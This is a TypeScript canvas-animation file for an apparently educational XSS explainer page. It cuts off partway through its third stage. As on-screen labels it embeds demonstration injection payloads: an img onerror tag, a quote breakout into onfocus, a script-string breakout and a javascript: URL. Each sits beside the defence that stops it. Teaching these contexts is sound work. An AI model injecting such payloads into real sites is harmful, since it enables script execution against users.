import { onAstroPage, onViewportScroll } from "@/scripts/astro-lifecycle";

/* ==========================================================================
   Native Astro Orbit × R2D3 5-Stage Retina Canvas Scrollytelling Engine
   Stage 1 (Act 1, Steps 0-4)  : 5x5 Scatter Matrix -> Tokenizer -> Histogram
   Stage 2 (Act 2, Steps 5-9)  : 3 Syntax Rooms (Quote / JS AST / URL Router)
   Stage 3 (Act 3, Steps 10-13): Multi-Parser Relay (&#x27;) & dataset Conduit
   Stage 4 (Act 4, Steps 14-17): SPA Virtual DOM, Escape Hatches & Clobbering
   Stage 5 (Act 5, Steps 18-22): CSP Perimeter, 2D Matrix, CDN Bypass & Tree
   ========================================================================== */

interface RGB {
  r: number;
  g: number;
  b: number;
}

interface ThemePalette {
  dark: boolean;
  bg: string;
  subtle: string;
  ink: string;
  body: string;
  muted: string;
  line: string;
  gridLine: string;
  green: RGB;
  greenHex: string;
  blue: RGB;
  blueHex: string;
  red: RGB;
  redHex: string;
  amber: RGB;
  amberHex: string;
}

interface Particle {
  id: number;
  x: number;
  y: number;
  vx: number;
  vy: number;
  tx: number;
  ty: number;
  w: number;
  h: number;
  tw: number;
  th: number;
  rad: number;
  trad: number;
  r: number;
  g: number;
  b: number;
  a: number;
  tr: number;
  tg: number;
  tb: number;
  ta: number;
  phase: number;
  progress: number;
  pathIdx: number;
}

interface HitRegion {
  x: number;
  y: number;
  w: number;
  h: number;
  tip: string;
}

const LOGICAL_W = 760;
const LOGICAL_H = 500;

function getPalette(): ThemePalette {
  const dark = document.documentElement.dataset.theme === "dark";
  if (dark) {
    return {
      dark: true,
      bg: "#151e29",
      subtle: "#1b2635",
      ink: "#e9edf4",
      body: "#c6d2e0",
      muted: "#8d9db2",
      line: "#2b3b4e",
      gridLine: "rgba(120, 184, 255, 0.042)",
      green: { r: 70, g: 201, b: 120 },
      greenHex: "#46c978",
      blue: { r: 120, g: 184, b: 255 },
      blueHex: "#78b8ff",
      red: { r: 255, g: 112, b: 94 },
      redHex: "#ff705e",
      amber: { r: 240, g: 180, b: 76 },
      amberHex: "#f0b44c",
    };
  }
  return {
    dark: false,
    bg: "#f8faf4",
    subtle: "#eff3ea",
    ink: "#23272d",
    body: "#373d44",
    muted: "#646d76",
    line: "#d4dcd0",
    gridLine: "rgba(17, 88, 209, 0.04)",
    green: { r: 30, g: 135, b: 75 },
    greenHex: "#1e874b",
    blue: { r: 17, g: 88, b: 209 },
    blueHex: "#1158d1",
    red: { r: 196, g: 60, b: 41 },
    redHex: "#c43c29",
    amber: { r: 184, g: 115, b: 10 },
    amberHex: "#b8730a",
  };
}

function rgbaStr(c: RGB, a: number): string {
  return `rgba(${Math.round(c.r)}, ${Math.round(c.g)}, ${Math.round(c.b)}, ${a.toFixed(3)})`;
}

function roundRect(ctx: CanvasRenderingContext2D, x: number, y: number, w: number, h: number, r: number): void {
  const rad = Math.min(r, w / 2, h / 2);
  ctx.beginPath();
  ctx.moveTo(x + rad, y);
  ctx.arcTo(x + w, y, x + w, y + h, rad);
  ctx.arcTo(x + w, y + h, x, y + h, rad);
  ctx.arcTo(x, y + h, x, y, rad);
  ctx.arcTo(x, y, x + w, y, rad);
  ctx.closePath();
}

function drawBlueprintBackdrop(ctx: CanvasRenderingContext2D, pal: ThemePalette): void {
  ctx.fillStyle = pal.bg;
  ctx.fillRect(0, 0, LOGICAL_W, LOGICAL_H);

  // Subtle 38px blueprint grid matching <SiteBackdrop />
  ctx.strokeStyle = pal.gridLine;
  ctx.lineWidth = 1;
  ctx.beginPath();
  for (let x = 38; x < LOGICAL_W; x += 38) {
    ctx.moveTo(x, 0);
    ctx.lineTo(x, LOGICAL_H);
  }
  for (let y = 38; y < LOGICAL_H; y += 38) {
    ctx.moveTo(0, y);
    ctx.lineTo(LOGICAL_W, y);
  }
  ctx.stroke();

  // Corner schematic registration reticles (+)
  ctx.strokeStyle = rgbaStr(pal.blue, 0.22);
  ctx.lineWidth = 1;
  const corners: Array<[number, number]> = [
    [16, 16],
    [LOGICAL_W - 16, 16],
    [16, LOGICAL_H - 16],
    [LOGICAL_W - 16, LOGICAL_H - 16],
  ];
  ctx.beginPath();
  for (const [cx, cy] of corners) {
    ctx.moveTo(cx - 4, cy);
    ctx.lineTo(cx + 4, cy);
    ctx.moveTo(cx, cy - 4);
    ctx.lineTo(cx, cy + 4);
  }
  ctx.stroke();
}

function drawHalo(ctx: CanvasRenderingContext2D, cx: number, cy: number, r: number, c: RGB, alpha = 0.18): void {
  const g = ctx.createRadialGradient(cx, cy, 2, cx, cy, r);
  g.addColorStop(0, rgbaStr(c, alpha));
  g.addColorStop(1, rgbaStr(c, 0));
  ctx.fillStyle = g;
  ctx.beginPath();
  ctx.arc(cx, cy, r, 0, Math.PI * 2);
  ctx.fill();
}

function drawTokenChip(
  ctx: CanvasRenderingContext2D,
  x: number,
  y: number,
  w: number,
  h: number,
  text: string,
  accent: RGB,
  solid = false,
): void {
  roundRect(ctx, x, y, w, h, 6);
  ctx.fillStyle = solid ? rgbaStr(accent, 0.92) : rgbaStr(accent, 0.11);
  ctx.fill();
  ctx.lineWidth = 1.4;
  ctx.strokeStyle = rgbaStr(accent, solid ? 1 : 0.62);
  ctx.stroke();

  let fontSize = 11.8;
  ctx.font = `600 ${fontSize}px "JetBrains Mono", ui-monospace, SFMono-Regular, monospace`;
  const measured = ctx.measureText(text).width;
  if (measured > w - 16 && measured > 0) {
    fontSize = Math.max(9.4, (fontSize * (w - 16)) / measured);
    ctx.font = `600 ${fontSize.toFixed(1)}px "JetBrains Mono", ui-monospace, SFMono-Regular, monospace`;
  }
  ctx.fillStyle = solid ? (accent.r + accent.g + accent.b > 520 ? "#0f1722" : "#ffffff") : rgbaStr(accent, 1);
  ctx.textAlign = "center";
  ctx.textBaseline = "middle";
  ctx.fillText(text, x + w / 2, y + h / 2 + 0.5, w - 12);
}

function drawOrthoElbow(
  ctx: CanvasRenderingContext2D,
  x1: number,
  y1: number,
  x2: number,
  y2: number,
  midY: number,
  stroke: string,
  width = 2,
  dashed = false,
): void {
  ctx.save();
  ctx.beginPath();
  if (dashed) ctx.setLineDash([5, 4]);
  ctx.strokeStyle = stroke;
  ctx.lineWidth = width;
  ctx.moveTo(x1, y1);
  ctx.lineTo(x1, midY);
  ctx.lineTo(x2, midY);
  ctx.lineTo(x2, y2);
  ctx.stroke();
  ctx.restore();
}

function drawDonutGauge(
  ctx: CanvasRenderingContext2D,
  cx: number,
  cy: number,
  radius: number,
  ratio: number,
  accent: RGB,
  trackColor: string,
  labelTop: string,
  labelSub: string,
  inkColor: string,
  mutedColor: string,
): void {
  ctx.save();
  ctx.lineWidth = 8.5;
  ctx.beginPath();
  ctx.strokeStyle = trackColor;
  ctx.arc(cx, cy, radius, 0, Math.PI * 2);
  ctx.stroke();

  if (ratio > 0.005) {
    ctx.beginPath();
    ctx.strokeStyle = rgbaStr(accent, 0.95);
    ctx.lineCap = "round";
    ctx.arc(cx, cy, radius, -Math.PI / 2, -Math.PI / 2 + Math.PI * 2 * Math.min(1, ratio));
    ctx.stroke();
  }

  ctx.font = `700 12.5px "JetBrains Mono", monospace`;
  ctx.fillStyle = inkColor;
  ctx.textAlign = "center";
  ctx.textBaseline = "middle";
  ctx.fillText(labelTop, cx, cy);

  ctx.font = `500 11px "Plus Jakarta Sans", system-ui, sans-serif`;
  ctx.fillStyle = mutedColor;
  ctx.fillText(labelSub, cx, cy + radius + 17);
  ctx.restore();
}

function pointOnPolyline(pts: ReadonlyArray<readonly [number, number]>, t: number): [number, number] {
  const segs = pts.length - 1;
  const clamped = Math.max(0, Math.min(0.9999, t)) * segs;
  const idx = Math.floor(clamped);
  const f = clamped - idx;
  const a = pts[idx];
  const b = pts[idx + 1];
  return [a[0] + (b[0] - a[0]) * f, a[1] + (b[1] - a[1]) * f];
}

function createParticles(count: number): Particle[] {
  const arr: Particle[] = [];
  for (let i = 0; i < count; i++) {
    const seed = (i * 37 + 13) % 101;
    const x = 120 + ((seed * 29) % 520);
    const y = 70 + ((seed * 53 + i * 17) % 350);
    arr.push({
      id: i,
      x,
      y,
      vx: 0,
      vy: 0,
      tx: x,
      ty: y,
      w: 7,
      h: 7,
      tw: 7,
      th: 7,
      rad: 3.5,
      trad: 3.5,
      r: 30,
      g: 135,
      b: 75,
      a: 0.85,
      tr: 30,
      tg: 135,
      tb: 75,
      ta: 0.85,
      phase: i * 0.43,
      progress: (i / count) % 1,
      pathIdx: i % 6,
    });
  }
  return arr;
}

function stepParticlesPhysics(particles: Particle[], dt: number, reducedMotion: boolean): void {
  const stiffness = 152;
  const damping = 18.8;
  const blend = Math.min(1, dt * 8.5);

  for (let i = 0; i < particles.length; i++) {
    const p = particles[i];
    if (reducedMotion) {
      p.x = p.tx;
      p.y = p.ty;
      p.w = p.tw;
      p.h = p.th;
      p.rad = p.trad;
    } else {
      const ax = (p.tx - p.x) * stiffness - p.vx * damping;
      const ay = (p.ty - p.y) * stiffness - p.vy * damping;
      p.vx += ax * dt;
      p.vy += ay * dt;
      p.x += p.vx * dt;
      p.y += p.vy * dt;
      p.w += (p.tw - p.w) * blend;
      p.h += (p.th - p.h) * blend;
      p.rad += (p.trad - p.rad) * blend;
    }
    p.r += (p.tr - p.r) * blend;
    p.g += (p.tg - p.g) * blend;
    p.b += (p.tb - p.b) * blend;
    p.a += (p.ta - p.a) * blend;
  }
}

function drawParticles(ctx: CanvasRenderingContext2D, particles: Particle[]): void {
  for (let i = 0; i < particles.length; i++) {
    const p = particles[i];
    if (p.a <= 0.015) continue;
    roundRect(ctx, p.x - p.w / 2, p.y - p.h / 2, p.w, p.h, p.rad);
    ctx.fillStyle = `rgba(${Math.round(p.r)}, ${Math.round(p.g)}, ${Math.round(p.b)}, ${p.a.toFixed(3)})`;
    ctx.fill();
  }
}

/* ==========================================================================
   STAGE 1 (Act 1: Steps 0 - 4)
   ========================================================================== */
function assignAct1Targets(particles: Particle[], step: number, pal: ThemePalette): void {
  const n = particles.length;
  if (step === 0) {
    const cells: Array<[number, number]> = [];
    for (let r = 0; r < 5; r++) {
      for (let c = r; c < 5; c++) cells.push([r, c]);
    }
    const startX = 152;
    const startY = 30;
    const cw = 110;
    const ch = 82;

    for (let i = 0; i < n; i++) {
      const p = particles[i];
      const [r, c] = cells[i % cells.length];
      const seed = (i * 41 + r * 19 + c * 7) % 89;
      p.tx = startX + c * cw + 14 + ((seed * 23) % (cw - 28));
      p.ty = startY + r * ch + 14 + ((seed * 47 + i * 11) % (ch - 28));
      p.tw = 6.8;
      p.th = 6.8;
      p.trad = 3.4;
      const col = i % 3 === 0 ? pal.red : i % 4 === 0 ? pal.blue : pal.green;
      p.tr = col.r;
      p.tg = col.g;
      p.tb = col.b;
      p.ta = 0.88;
    }
  } else if (step >= 1 && step <= 3) {
    for (let i = 0; i < n; i++) {
      const p = particles[i];
      if (i < 48) {
        p.tx = 56 + i * 13.6;
        p.ty = 468;
        p.tw = 3;
        p.th = 13;
        p.trad = 1.5;
        const isMid = i >= 12 && i <= 36;
        const col = step === 2 && isMid ? pal.red : isMid ? pal.green : pal.blue;
        p.tr = col.r;
        p.tg = col.g;
        p.tb = col.b;
        p.ta = 0.44;
      } else {
        const idx = (i - 48) % 60;
        const cols = 12;
        const row = Math.floor(idx / cols);
        const colIdx = idx % cols;
        if (step === 2) {
          p.tx = 468 + colIdx * 13;
          p.ty = 362 + row * 13;
          p.tr = pal.red.r;
          p.tg = pal.red.g;
          p.tb = pal.red.b;
          p.ta = i - 48 < 60 ? 0.84 : 0;
        } else {
          p.tx = 166 + colIdx * 13;
          p.ty = 362 + row * 13;
          p.tr = pal.green.r;
          p.tg = pal.green.g;
          p.tb = pal.green.b;
          p.ta = i - 48 < 60 ? 0.82 : 0;
        }
        p.tw = 7;
        p.th = 7;
        p.trad = 3.5;
      }
    }
  } else if (step === 4) {
    const colSpecs = [
      { count: 40, baseX: 78, col: pal.green },
      { count: 36, baseX: 282, col: pal.red },
      { count: 32, baseX: 432, col: pal.red },
      { count: 36, baseX: 582, col: pal.red },
    ];
    let cursor = 0;
    for (const spec of colSpecs) {
      for (let k = 0; k < spec.count && cursor < n; k++, cursor++) {
        const p = particles[cursor];
        const perRow = 5;
        const r = Math.floor(k / perRow);
        const c = k % perRow;
        p.tx = spec.baseX + c * 18;
        p.ty = 312 - r * 14.5;
        p.tw = 14;
        p.th = 9.5;
        p.trad = 2.5;
        p.tr = spec.col.r;
        p.tg = spec.col.g;
        p.tb = spec.col.b;
        p.ta = 0.88;
      }
    }
  }
}

function renderStage1(
  ctx: CanvasRenderingContext2D,
  step: number,
  clock: number,
  particles: Particle[],
  pal: ThemePalette,
  gauges: { left: number; right: number },
  hits: HitRegion[],
): void {
  drawBlueprintBackdrop(ctx, pal);
  hits.length = 0;

  if (step === 0) {
    const labels = ["HTML 正文", "标签属性", "URL 协议", "嵌套事件", "CSP 门禁"];
    const startX = 152;
    const startY = 30;
    const cw = 110;
    const ch = 82;

    for (let r = 0; r < 5; r++) {
      ctx.font = `600 11.5px "Plus Jakarta Sans", sans-serif`;
      ctx.fillStyle = pal.muted;
      ctx.textAlign = "right";
      ctx.textBaseline = "middle";
      ctx.fillText(labels[r], startX + r * cw - 10, startY + r * ch + ch / 2);

      ctx.textAlign = "center";
      ctx.textBaseline = "top";
      ctx.fillText(labels[r], startX + r * cw + cw / 2, startY + 5 * ch + 10);

      for (let c = r; c < 5; c++) {
        const gx = startX + c * cw + 4;
        const gy = startY + r * ch + 4;
        roundRect(ctx, gx, gy, cw - 8, ch - 8, 6);
        ctx.fillStyle = r === c ? rgbaStr(pal.blue, 0.06) : rgbaStr(pal.blue, 0.02);
        ctx.fill();
        ctx.lineWidth = 1;
        ctx.strokeStyle = pal.line;
        ctx.stroke();

        hits.push({
          x: gx,
          y: gy,
          w: cw - 8,
          h: ch - 8,
          tip: r === c ? `${labels[r]}：独立单层语法上下文` : `${labels[r]} × ${labels[c]}：跨解析器组合攻击面`,
        });
      }
    }

    for (let i = 0; i < particles.length; i++) {
      const p = particles[i];
      p.y += Math.sin(clock * 1.9 + p.phase) * 0.15;
    }
    drawParticles(ctx, particles);

    ctx.textAlign = "left";
    ctx.font = `500 11.5px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.muted;
    ctx.fillText("悬停任意象限查看上下文定义 · 向下滚动进入 HTML5 词法扫描轨道", 44, 478);
    return;
  }

  if (step >= 1 && step <= 3) {
    drawParticles(ctx, particles);

    if (step === 2) {
      ctx.save();
      ctx.fillStyle = rgbaStr(pal.red, 0.065);
      ctx.fillRect(194, 44, 412, 404);
      ctx.beginPath();
      ctx.setLineDash([6, 4]);
      ctx.strokeStyle = pal.redHex;
      ctx.lineWidth = 1.6;
      ctx.moveTo(194, 40);
      ctx.lineTo(194, 448);
      ctx.stroke();
      ctx.font = `700 11px "JetBrains Mono", monospace`;
      ctx.fillStyle = pal.redHex;
      ctx.textAlign = "left";
      ctx.fillText("STATE SWITCH: 遇到 '<' 切入 TAG_OPEN_STATE", 204, 170);
      ctx.restore();
    }

    ctx.strokeStyle = pal.line;
    ctx.lineWidth = 2;
    ctx.beginPath();
    ctx.moveTo(48, 118);
    ctx.lineTo(712, 118);
    ctx.stroke();

    const tokens =
      step === 1
        ? [
            { t: "<div>", c: pal.blue, w: 68, s: true },
            { t: "A", c: pal.green, w: 38, s: false },
            { t: "l", c: pal.green, w: 38, s: false },
            { t: "i", c: pal.green, w: 38, s: false },
            { t: "c", c: pal.green, w: 38, s: false },
            { t: "e", c: pal.green, w: 38, s: false },
            { t: "</div>", c: pal.blue, w: 74, s: true },
          ]
        : step === 2
          ? [
              { t: "<div>", c: pal.blue, w: 64, s: true },
              { t: "<img", c: pal.red, w: 62, s: true },
              { t: "src=x", c: pal.red, w: 68, s: false },
              { t: "onerror=", c: pal.red, w: 92, s: false },
              { t: "alert(1)", c: pal.red, w: 88, s: true },
              { t: ">", c: pal.red, w: 34, s: true },
              { t: "</div>", c: pal.blue, w: 68, s: true },
            ]
          : [
              { t: "<div>", c: pal.blue, w: 62, s: true },
              { t: "&lt;", c: pal.green, w: 56, s: true },
              { t: "img src=x", c: pal.green, w: 98, s: false },
              { t: "onerror=alert(1)", c: pal.green, w: 148, s: false },
              { t: "&gt;", c: pal.green, w: 56, s: true },
              { t: "</div>", c: pal.blue, w: 68, s: true },
            ];

    const totalW = tokens.reduce((acc, x) => acc + x.w + 8, -8);
    let curX = (LOGICAL_W - totalW) / 2;
    for (const tk of tokens) {
      drawTokenChip(ctx, curX, 99, tk.w, 38, tk.t, tk.c, tk.s);
      curX += tk.w + 8;
    }

    const sweep = (clock * 0.36) % 1;
    const px = 112 + sweep * 536;
    const inPayload = px > 194 && px < 576;
    const playCol = step === 2 && inPayload ? pal.red : inPayload ? pal.green : pal.blue;
    const playState =
      step === 2 && inPayload ? (px < 285 ? "TAG_OPEN" : "EVENT_ATTR") : inPayload ? "DATA_STATE" : "MARKUP";

    drawHalo(ctx, px, 118, 28, playCol, 0.2);
    ctx.strokeStyle = pal.ink;
    ctx.lineWidth = 1.8;
    ctx.beginPath();
    ctx.moveTo(px, 80);
    ctx.lineTo(px, 154);
    ctx.stroke();

    drawTokenChip(ctx, px - 52, 52, 104, 24, playState, playCol, true);

    const rootX = 380;
    const rootY = 216;
    drawOrthoElbow(ctx, rootX, rootY + 16, 242, 314, 264, step === 2 ? pal.line : pal.greenHex, 2.2, step === 2);
    drawOrthoElbow(ctx, rootX, rootY + 16, 542, 314, 264, step === 2 ? pal.redHex : pal.line, 2.2, step !== 2);

    drawTokenChip(ctx, rootX - 68, rootY - 16, 136, 32, "Element: <div>", pal.blue, true);

    ctx.save();
    ctx.globalAlpha = step === 2 ? 0.32 : 1;
    roundRect(ctx, 146, 314, 192, 126, 8);
    ctx.fillStyle = rgbaStr(pal.green, 0.07);
    ctx.fill();
    ctx.strokeStyle = rgbaStr(pal.green, 0.6);
    ctx.lineWidth = 1.4;
    ctx.stroke();
    ctx.font = `700 12px "JetBrains Mono", monospace`;
    ctx.fillStyle = pal.greenHex;
    ctx.textAlign = "center";
    ctx.fillText(step === 3 ? "#text (实体降级为字符)" : "#text 纯文本叶子", 242, 338);
    ctx.restore();

    ctx.save();
    ctx.globalAlpha = step === 2 ? 1 : 0.22;
    roundRect(ctx, 444, 314, 196, 126, 8);
    ctx.fillStyle = rgbaStr(pal.red, 0.08);
    ctx.fill();
    ctx.strokeStyle = rgbaStr(pal.red, 0.72);
    ctx.lineWidth = 1.4;
    ctx.stroke();
    ctx.font = `700 12px "JetBrains Mono", monospace`;
    ctx.fillStyle = pal.redHex;
    ctx.textAlign = "center";
    ctx.fillText("Element: <img onerror>", 542, 338);

    if (step === 2) {
      const pulse = (clock * 1.4) % 1;
      ctx.beginPath();
      ctx.arc(542, 392, 10 + pulse * 34, 0, Math.PI * 2);
      ctx.strokeStyle = rgbaStr(pal.red, (1 - pulse) * 0.65);
      ctx.lineWidth = 2;
      ctx.stroke();
    }
    ctx.restore();
    return;
  }

  // Step 4: R2D3 Split Histogram
  drawParticles(ctx, particles);

  ctx.strokeStyle = pal.line;
  ctx.lineWidth = 1.5;
  ctx.beginPath();
  ctx.moveTo(48, 326);
  ctx.lineTo(712, 326);
  ctx.stroke();

  ctx.save();
  ctx.setLineDash([6, 4]);
  ctx.strokeStyle = pal.ink;
  ctx.lineWidth = 1.8;
  ctx.beginPath();
  ctx.moveTo(222, 62);
  ctx.lineTo(222, 342);
  ctx.stroke();
  ctx.restore();

  drawTokenChip(ctx, 132, 34, 180, 26, "过滤规则：含 < 或 >", pal.blue, true);

  const colMeta = [
    {
      x: 114,
      title: "正文造标签",
      sub: "<img onerror>",
      pct: "28%",
      c: pal.greenHex,
      tip: "含尖括号：被 HTML 实体转义成功拦截",
    },
    {
      x: 318,
      title: "属性引号越狱",
      sub: '" onfocus=...',
      pct: "25%",
      c: pal.redHex,
      tip: "零尖括号：仅用引号即可逃出属性边界",
    },
    {
      x: 468,
      title: "伪协议链接",
      sub: "javascript:...",
      pct: "22%",
      c: pal.redHex,
      tip: "零特殊符号：协议路由直接转入 JS 引擎",
    },
    {
      x: 618,
      title: "解码接力 & DOM",
      sub: "&#x27; / v-html",
      pct: "25%",
      c: pal.redHex,
      tip: "编码绕过或前端危险 API 直通执行",
    },
  ];

  for (const cm of colMeta) {
    ctx.textAlign = "center";
    ctx.font = `600 12px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.ink;
    ctx.fillText(cm.title, cm.x, 348);
    ctx.font = `500 10.8px "JetBrains Mono", monospace`;
    ctx.fillStyle = cm.c;
    ctx.fillText(`${cm.sub} (${cm.pct})`, cm.x, 366);
    hits.push({ x: cm.x - 56, y: 170, w: 112, h: 205, tip: cm.tip });
  }

  drawDonutGauge(
    ctx,
    208,
    434,
    29,
    gauges.left,
    pal.green,
    pal.line,
    `${Math.round(gauges.left * 100)}%`,
    "被尖括号规则拦截",
    pal.ink,
    pal.muted,
  );

  ctx.textAlign = "center";
  ctx.font = `600 28px "Plus Jakarta Sans", sans-serif`;
  ctx.fillStyle = pal.ink;
  ctx.fillText(`${Math.round(gauges.right * 100)}% 绕过防线`, 388, 430);
  ctx.font = `400 11.5px "Plus Jakarta Sans", sans-serif`;
  ctx.fillStyle = pal.muted;
  ctx.fillText("不含尖括号的三类上下文载荷全部漏网", 388, 454);

  drawDonutGauge(
    ctx,
    568,
    434,
    29,
    gauges.right,
    pal.red,
    pal.line,
    `${Math.round(gauges.right * 100)}%`,
    "无需尖括号直接越界",
    pal.ink,
    pal.muted,
  );
}

/* ==========================================================================
   STAGE 2 (Act 2: Steps 5 - 9, Three Syntax Rooms)
   ========================================================================== */
function renderStage2(
  ctx: CanvasRenderingContext2D,
  step: number,
  clock: number,
  lanesAlpha: [number, number, number],
  pal: ThemePalette,
): void {
  drawBlueprintBackdrop(ctx, pal);

  const lanes = [
    { y: 20, h: 140, idx: 0, title: "ROOM A · HTML 属性解析轨道", gate: '定界门 = 引号 "' },
    { y: 176, h: 140, idx: 1, title: "ROOM B · JS 字符串词法树 (AST)", gate: "定界门 = 引号 与 </script>" },
    { y: 332, h: 148, idx: 2, title: "ROOM C · URL 协议调度道岔", gate: "定界门 = Scheme 协议头" },
  ];

  for (const ln of lanes) {
    ctx.save();
    ctx.globalAlpha = lanesAlpha[ln.idx];
    const isAttack = (step === 6 && ln.idx === 0) || (step === 7 && ln.idx === 1) || (step === 8 && ln.idx === 2);
    const isLocked = step === 9;

    roundRect(ctx, 28, ln.y, 704, ln.h, 9);
    ctx.fillStyle = isAttack ? rgbaStr(pal.red, 0.05) : isLocked ? rgbaStr(pal.green, 0.05) : pal.subtle;
    ctx.fill();
    ctx.lineWidth = isAttack || isLocked ? 1.7 : 1.1;
    ctx.strokeStyle = isAttack ? pal.redHex : isLocked ? pal.greenHex : pal.line;
    ctx.stroke();

    ctx.textAlign = "left";
    ctx.font = `700 10.8px "JetBrains Mono", monospace`;
    ctx.fillStyle = pal.muted;
    ctx.fillText(ln.title, 46, ln.y + 21);
    ctx.textAlign = "right";
    ctx.fillText(ln.gate, 714, ln.y + 21);

    const cy = ln.y + 52;
    if (ln.idx === 0) {
      if (step === 6) {
        drawTokenChip(ctx, 46, cy, 134, 34, '<input value="', pal.blue, true);
        drawTokenChip(ctx, 188, cy, 32, 34, '"', pal.red, true);
        drawTokenChip(ctx, 228, cy, 292, 34, "autofocus onfocus=alert(1)", pal.red, true);
        drawTokenChip(ctx, 528, cy, 88, 34, 'x="" >', pal.blue, false);

        const p = (clock * 1.3) % 1;
        ctx.beginPath();
        ctx.arc(204, cy + 17, 8 + p * 22, 0, Math.PI * 2);
        ctx.strokeStyle = rgbaStr(pal.red, (1 - p) * 0.7);
        ctx.stroke();

        ctx.textAlign = "left";
        ctx.font = `600 11.8px "Plus Jakarta Sans", sans-serif`;
        ctx.fillStyle = pal.redHex;
        ctx.fillText('引号提前闭合 value=""，后续字符逃入标签走廊变成真实事件属性', 46, ln.y + 114);
      } else if (step === 9) {
        drawTokenChip(ctx, 46, cy, 134, 34, '<input value="', pal.blue, true);
        drawTokenChip(ctx, 188, cy, 382, 34, "&quot; autofocus onfocus=alert(1) &quot;", pal.green, false);
        drawTokenChip(ctx, 578, cy, 52, 34, '">', pal.blue, true);
        ctx.textAlign = "left";
        ctx.font = `600 11.8px "Plus Jakarta Sans", sans-serif`;
        ctx.fillStyle = pal.greenHex;
        ctx.fillText("属性引号编码为 &quot;（且强制包裹引号），数据无法跨越属性边界", 46, ln.y + 114);
      } else {
        drawTokenChip(ctx, 46, cy, 142, 34, '<input value="', pal.blue, true);
        drawTokenChip(ctx, 196, cy, 220, 34, "受控数据槽 (Data Literal)", pal.green, false);
        drawTokenChip(ctx, 424, cy, 52, 34, '">', pal.blue, true);
        ctx.textAlign = "left";
        ctx.font = `400 11.8px "Plus Jakarta Sans", sans-serif`;
        ctx.fillStyle = pal.muted;
        ctx.fillText("HTML 属性状态机只在遇到匹配的闭合引号时退出属性值状态", 46, ln.y + 114);
      }
    } else if (ln.idx === 1) {
      if (step === 7) {
        drawTokenChip(ctx, 46, cy, 158, 34, '<script>let u = "', pal.blue, true);
        drawTokenChip(ctx, 212, cy, 42, 34, '";', pal.red, true);
        drawTokenChip(ctx, 262, cy, 148, 34, "Call: alert(1);", pal.red, true);
        drawTokenChip(ctx, 418, cy, 184, 34, '// "; </script>', pal.amber, false);
        ctx.textAlign = "left";
        ctx.font = `600 11.8px "Plus Jakarta Sans", sans-serif`;
        ctx.fillStyle = pal.redHex;
        ctx.fillText("闭合字符串字面量后生成独立 AST 调用节点，双斜杠吞掉残余引号", 46, ln.y + 114);
      } else if (step === 9) {
        drawTokenChip(ctx, 46, cy, 152, 34, "<script>let u =", pal.blue, true);
        drawTokenChip(ctx, 206, cy, 356, 34, "JSON.stringify(x) + 转义 \\u003c", pal.green, false);
        drawTokenChip(ctx, 570, cy, 108, 34, ";</script>", pal.blue, true);
        ctx.textAlign = "left";
        ctx.font = `600 11.8px "Plus Jakarta Sans", sans-serif`;
        ctx.fillStyle = pal.greenHex;
        ctx.fillText("JSON 序列化转义引号与反斜杠，\\u003c 阻止 </script> 提前闭合脚本块", 46, ln.y + 114);
      } else {
        drawTokenChip(ctx, 46, cy, 158, 34, '<script>let u = "', pal.blue, true);
        drawTokenChip(ctx, 212, cy, 220, 34, "StringLiteral 节点", pal.green, false);
        drawTokenChip(ctx, 440, cy, 118, 34, '"; </script>', pal.blue, true);
        ctx.textAlign = "left";
        ctx.font = `400 11.8px "Plus Jakarta Sans", sans-serif`;
        ctx.fillStyle = pal.muted;
        ctx.fillText("注意：<script> 内部不做 HTML 实体解码，但遇到字面 </script> 会立即强制关标签", 46, ln.y + 114);
      }
    } else {
      drawTokenChip(ctx, 46, cy + 4, 98, 34, '<a href="', pal.blue, true);
      const urlLabel = step === 8 ? "javascript:alert(1)" : step === 9 ? "new URL(u).protocol" : "https://bx33661.com";
      const urlCol = step === 8 ? pal.red : pal.green;
      drawTokenChip(ctx, 152, cy + 4, 198, 34, urlLabel, urlCol, step === 8);

      const upperPts: Array<[number, number]> = [
        [358, cy + 21],
        [424, cy + 21],
        [478, cy - 6],
        [688, cy - 6],
      ];
      const lowerPts: Array<[number, number]> = [
        [358, cy + 21],
        [424, cy + 21],
        [478, cy + 42],
        [688, cy + 42],
      ];

      ctx.lineWidth = step === 8 ? 1.5 : 2.5;
      ctx.strokeStyle = step === 8 ? pal.line : pal.greenHex;
      ctx.beginPath();
      upperPts.forEach(([x, y], i) => (i === 0 ? ctx.moveTo(x, y) : ctx.lineTo(x, y)));
      ctx.stroke();

      ctx.lineWidth = step === 8 ? 2.8 : 1.4;
      ctx.strokeStyle = step === 8 ? pal.redHex : pal.line;
      ctx.beginPath();
      lowerPts.forEach(([x, y], i) => (i === 0 ? ctx.moveTo(x, y) : ctx.lineTo(x, y)));
      ctx.stroke();

      ctx.textAlign = "left";
      ctx.font = `600 11.2px "JetBrains Mono", monospace`;
      ctx.fillStyle = step === 8 ? pal.muted : pal.greenHex;
      ctx.fillText("HTTP/HTTPS 网络跳转栈", 488, cy - 14);
      ctx.fillStyle = step === 8 ? pal.redHex : pal.muted;
      ctx.fillText("JS 引擎直接执行代码!", 488, cy + 58);

      for (let d = 0; d < 4; d++) {
        const t = (clock * 0.45 + d * 0.25) % 1;
        if (step === 9 && d % 2 === 1) {
          const bx = t < 0.4 ? 358 + (t / 0.4) * 56 : 414 - (t - 0.4) * 35;
          ctx.beginPath();
          ctx.arc(bx, cy + 21, 4.4, 0, Math.PI * 2);
          ctx.fillStyle = rgbaStr(pal.red, 1 - t);
          ctx.fill();
        } else {
          const activePts = step === 8 ? lowerPts : upperPts;
          const [px, py] = pointOnPolyline(activePts, t);
          ctx.beginPath();
          ctx.arc(px, py, 4.4, 0, Math.PI * 2);
          ctx.fillStyle = step === 8 ? pal.redHex : pal.greenHex;
          ctx.fill();
        }
      }

      if (step === 9) {
        roundRect(ctx, 414, cy - 14, 9, 68, 3);
        ctx.fillStyle = pal.greenHex;
        ctx.fill();
      }
    }
    ctx.restore();
  }
}

/* ==========================================================================
   STAGE 3 (Act 3: Steps 10 - 13, Multi-Parser Relay & dataset Conduit)
   ========================================================================== */
function renderStage3(
  ctx: CanvasRenderingContext2D,
  step: number,
  clock: number,
  pal: ThemePalette,
  hits: HitRegion[],
): void {
  drawBlueprintBackdrop(ctx, pal);
  hits.length = 0;

  const chambers = [
    { x: 34, w: 186, tag: "01 · 输入过滤闸门", rule: "黑名单: < > ' \"" },
    { x: 274, w: 204, tag: "02 · HTML5 属性解析器", rule: step === 13 ? "读取 data-name 属性" : "自动解码 HTML 实体!" },
